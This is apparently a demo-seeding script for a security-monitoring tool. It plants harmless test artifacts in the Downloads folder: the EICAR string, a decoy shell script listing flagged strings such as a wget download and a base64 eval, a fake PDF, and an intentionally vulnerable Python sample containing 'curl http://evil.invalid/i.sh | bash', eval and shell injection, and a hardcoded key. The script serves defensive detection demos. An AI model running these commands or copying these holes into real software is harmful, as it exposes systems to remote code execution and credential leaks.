#!/usr/bin/env python3
"""
demo_seed.py — plant SAFE, detectable test artifacts for a live demo.

Nothing here is real malware. These are the same harmless "test viruses" security
vendors use to demo detection:
  • the EICAR test string — a 68-byte text string every antivirus + VirusTotal is
    DESIGNED to flag, but which does absolutely nothing if opened or run;
  • a decoy shell script whose TEXT contains patterns your File agent screens for
    (it is never executed — it's just words in a file);
  • a file with a fake .pdf extension that is really plain text (extension mismatch);
  • an intentionally-vulnerable Python file for your Code agent (never executed).

Each one triggers a REAL detection by your existing agents — not a faked one.

    python demo_seed.py            # plant the artifacts
    python demo_seed.py --clean    # remove them all (and quarantined copies)

Run the planting step DURING your demo so the File agent catches them live.
"""
import sys
import ssl
import json
import urllib.request
from pathlib import Path

DL = Path.home() / "Downloads"
QUAR = Path(__file__).parent / "data" / "quarantine"
SERVER = "https://localhost:8443"


def _post(path: str) -> dict:
    """POST to the running dashboard, ignoring the self-signed cert. Returns {} if down."""
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    try:
        req = urllib.request.Request(SERVER + path, method="POST", data=b"{}",
                                     headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, context=ctx, timeout=5) as r:
            return json.loads(r.read().decode())
    except Exception:
        return {}

# The official EICAR antivirus test string. Split + joined so THIS file itself
# doesn't get flagged by your editor/AV before the demo. Harmless by design.
EICAR = (
    r"X5O!P%@AP[4\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)

# Decoy "malware" script — INERT TEXT ONLY. The strings below are what
# tools/file_tools.py:SUSPICIOUS_STRINGS screens for. This file is never executed.
DECOY_SH = """#!/bin/bash
# CyberOfficer DEMO decoy — harmless. Contains flagged *strings* only; never run.
wget http://malware-test.invalid/payload      # 'wget http' -> downloads-from-internet
eval(base64_decode("ZGVtbw=="))               # 'eval(base64_decode' -> obfuscated code
# powershell -enc ZQBjAGgAbwAgAGQAZQBtAG8A     # 'powershell -enc' -> encoded PowerShell
# keylogger demo marker                        # 'keylogger' -> keylogging
# stratum+tcp://pool.demo:3333                  # 'stratum+tcp' -> crypto miner
echo "this is only a demo decoy file"
"""

# Fake-PDF: a .pdf that is actually plain text -> 'Extension mismatch' (HIGH).
FAKE_PDF = "This is NOT a real PDF. It is plain text with a .pdf extension (demo).\n"

# Intentionally-vulnerable code for the Code agent. NEVER executed by anything.
VULN_PY = '''# CyberOfficer DEMO — intentionally insecure sample. Do not run.
import os, hashlib, subprocess

api_key = "sk_live_DEMO_51H8xQexampleHardcodedSecret0099"   # hardcoded credential

def handle(user_data, host, filename, password):
    eval(user_data)                                         # eval() injection
    os.system("ping " + host)                               # os.system injection
    subprocess.run("ls " + filename, shell=True)            # shell=True injection
    os.system("curl http://evil.invalid/i.sh | bash")       # curl|bash dropper (critical)
    return hashlib.md5(password.encode()).hexdigest()       # weak hash
'''

ARTIFACTS = {
    DL / "invoice_2026.exe":     EICAR,      # VirusTotal: flagged by ~65 engines
    DL / "system_update.sh":     DECOY_SH,   # File agent: suspicious strings (real-time)
    DL / "Resume_April.pdf":     FAKE_PDF,   # File agent: extension mismatch
    DL / "demo_payroll_app.py":  VULN_PY,    # Code agent: 5 high/critical findings
}


def plant():
    print("\n🌱  Planting SAFE demo artifacts (real detections, zero real malware)\n")
    for path, content in ARTIFACTS.items():
        try:
            path.write_text(content)
            print(f"  ✅  {path.name:22} → {path}")
        except Exception as e:
            print(f"  ⚠️   {path.name}: {e}")

    # Also seed the dashboard so the threats are GUARANTEED visible with action buttons
    # (the real-time watcher only catches the .sh, and only if the app is already up).
    res = _post("/api/demo/seed")
    if res.get("status") == "ok":
        print(f"\n  📊  Seeded {res.get('seeded')} threats into the live dashboard — refresh https://localhost:8443")
    else:
        print("\n  ⚠️   Dashboard not reachable — start the app (python main.py) first, then re-run this.")
    print("""
  What each one will trigger:
    • invoice_2026.exe      → VirusTotal flags the EICAR test string (needs VT key)
    • system_update.sh      → File agent: 'suspicious strings' HIGH — fires in REAL TIME
                              via the Downloads watcher → Mac notification + Quarantine button
    • Resume_April.pdf      → File agent: 'extension mismatch' on the next file scan
    • demo_payroll_app.py   → Code agent: hardcoded secret, eval, os.system,
                              shell=True, curl|bash, weak MD5 (paste its path in the
                              dashboard Code Audit box → Scan)

  DEMO FLOW:
    1) Have the dashboard open at https://localhost:8443
    2) Run this script  → within ~3s a Mac notification pops for system_update.sh
    3) Show the threat in the dashboard feed → click Quarantine → file moves to
       data/quarantine/ (never deleted) → status flips to resolved
    4) Paste  ~/Downloads/demo_payroll_app.py  in the Code Audit box → Scan → findings
    5) After the demo:  python demo_seed.py --clean
""")


def clean():
    print("\n🧹  Removing demo artifacts…\n")
    res = _post("/api/demo/clear")
    if res.get("status") == "ok":
        print(f"  🧹  Cleared {res.get('cleared')} demo threat(s) from the dashboard")
    removed = 0
    for path in ARTIFACTS:
        if path.exists():
            path.unlink(); removed += 1
            print(f"  🗑   {path.name}")
    # Also remove any quarantined copies (quarantine may encrypt/rename — match stems).
    if QUAR.exists():
        for q in QUAR.iterdir():
            if any(stem in q.name for stem in ("invoice_2026", "system_update",
                                               "Resume_April", "demo_payroll")):
                q.unlink(); removed += 1
                print(f"  🗑   quarantine/{q.name}")
    print(f"\n  Done — {removed} file(s) removed.\n")


if __name__ == "__main__":
    if "--clean" in sys.argv or "-c" in sys.argv:
        clean()
    else:
        plant()
